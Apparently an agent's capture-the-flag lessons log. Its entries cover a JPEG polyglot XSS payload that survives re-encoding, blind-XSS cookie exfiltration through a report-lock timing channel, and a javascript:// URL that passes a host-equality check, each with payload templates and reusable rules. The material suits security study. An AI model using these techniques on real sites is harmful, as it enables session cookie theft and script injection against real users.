- Evidence / verification status: verified; executed_payload: The uploaded asset's served bytes equaled the locally built JPEG; requesting the asset with the type query parameter set to text/html executed the payload's onload handler (its report beacon locked the report endpoint, and a calibration payload's measured timing matched its configured delay). No outside help used.
- Generalizable rule and prerequisites: When an upload pipeline re-encodes images it destroys metadata and trailing-data polyglots; instead embed the payload in the JPEG entropy-coded scan data by fitting Huffman-coded symbols to the desired bits while keeping the IDCT inside gamut, and search HTML-encoded variants of the same JS to find a feasible bit pattern. Prerequisites: know the exact encoder parameters so a local replica matches the served bytes, and a response path that parses the bytes as HTML.
- Confirmed helpful uses:

## ctf-web-2026-12-25-blind-xss-exfil-over-a-report-lock-timing-channel-with-chain - Blind XSS exfil over a report-lock timing channel with chained nibble visits
- Date: 2026-12-25
- Challenge type: Web: image CDN with a moderator bot and a busy-locked report endpoint; the secret sits in the moderator bot's browser storage and no external callback channel is allowed
- Symptom / obstacle: The stored XSS ran in the moderator bot but external callbacks were not allowed and a cross-colo CDN cache side channel failed because our fetch was a cache miss. The only observable side effect was that the report endpoint answers 429 while any report is being processed (about 10 s) and 200 when free.
- What failed and why: CDN cache probing missed because caches are not shared across colos; URL-validator bypasses and host tricks on the report endpoint were dead ends.
- What worked: The XSS page took the nibble index j from location.hash, read nibble v from its own cookie string, and scheduled navigator.sendBeacon('/report', url=origin) after D0+v*STEP ms. An external poller posted a report URL to get an accepted anchor at t0; a probe at about t0+21 s returns 429 only while the beacon lock is active, and polling the next index URL every 0.1 s until 200 yields offset = base + STEP*v while that same 200 report starts the next visit. A 200 at the probe is a miss that re-anchors the same index; alternating the probe offset on consecutive misses avoids a deadlock. Fitting only chained mid-run samples over several instances gave base about 21.6 s and step 0.86 s (RMSE about 0.19 s). Fresh anchors after idle biased the first offset by about +0.5 s, so only mid-run samples were used; noise about 0.2 s versus half-step 0.43 s required several samples and majority voting per nibble. Reading past the end of the string returns NaN, which yields v=0 and marks the terminator.
- Evidence / verification status: verified; accepted_submission: The nibble stream decoded to a complete flag string and the submission was accepted. No outside help used.
- Generalizable rule and prerequisites: If blind XSS has no outbound channel but the app has a global busy-lock endpoint the page can post to (report queue, scan queue), encode data as a delay before a same-origin beacon and let the attacker measure the lock with HTTP polls; reuse the poll's own URL for the next index to chain visits. Calibrate base and step from chained samples only because fresh anchors after idle are biased, majority-vote repeated samples per digit given the noise, and alternate probe offsets after misses.
- Confirmed helpful uses:

## ctf-web-2026-12-25-javascript-scheme-authority-host-bypasses-url-host-equality - javascript scheme authority host bypasses URL host equality check
- Date: 2026-12-25
- Challenge type: Web: redirect_uri host allowlist on a partner-link landing page with a support bot that opens reported same-site URLs
- Symptom / obstacle: The landing page navigated only when new URL(redirect_uri).host === '<ALLOWED_HOST>', a strict host equality check that seemed to allow only that host, while the report endpoint accepted only URLs on the site and a support bot opened them holding the flag cookie.
- What failed and why: Attacker hosts, userinfo, subdomains, trailing dots, backslash and port variants failed the server or host check; reflected values were rendered with textContent so there was no DOM XSS; wrapping several statements in parentheses inside the javascript URL gave a syntax error, and a payload whose completion value was a string made the browser replace the document before the exfiltration request completed.
- What worked: A non-special scheme written in authority form still gets a host from the WHATWG parser: new URL('javascript://<ALLOWED_HOST>/%0a<payload>').host === '<ALLOWED_HOST>'. The page then ran window.location = redirect_uri; Chromium's javascript: URL handler percent-decoded the body, %0a ended the leading // authority comment, and the JS ran in the page origin and read document.cookie. Keeping the completion value undefined with a trailing ;void 0 avoided document replacement, and an Image request to an HTTPS tunnel exfiltrated the cookie; local Chromium replication was followed by two support-bot report submissions that returned the same flag cookie.
- Evidence / verification status: verified; executed_payload: local Chromium 156 replica with a test cookie hit a callback carrying that cookie; after submitting the crafted outer URL to the report endpoint, the support bot (HeadlessChrome/151, Referer <TARGET>) requested the callback with the flag cookie on two submissions, the second on a unique URL variant.
- Generalizable rule and prerequisites: When a page or bot validates a URL only by comparing new URL(url).host to an allowed host, test javascript://<allowed-host>/%0a<payload>: WHATWG assigns a host to non-special authority-form URLs so the host check passes, and assigning the string to window.location executes the percent-decoded body in the current page origin. End the payload with ;void 0 so a string completion value does not replace the document. Prerequisites: the check looks at URL.host but not URL.protocol, the URL is later assigned to location in a browser, and no CSP blocks javascript: URLs.
- Confirmed helpful uses:
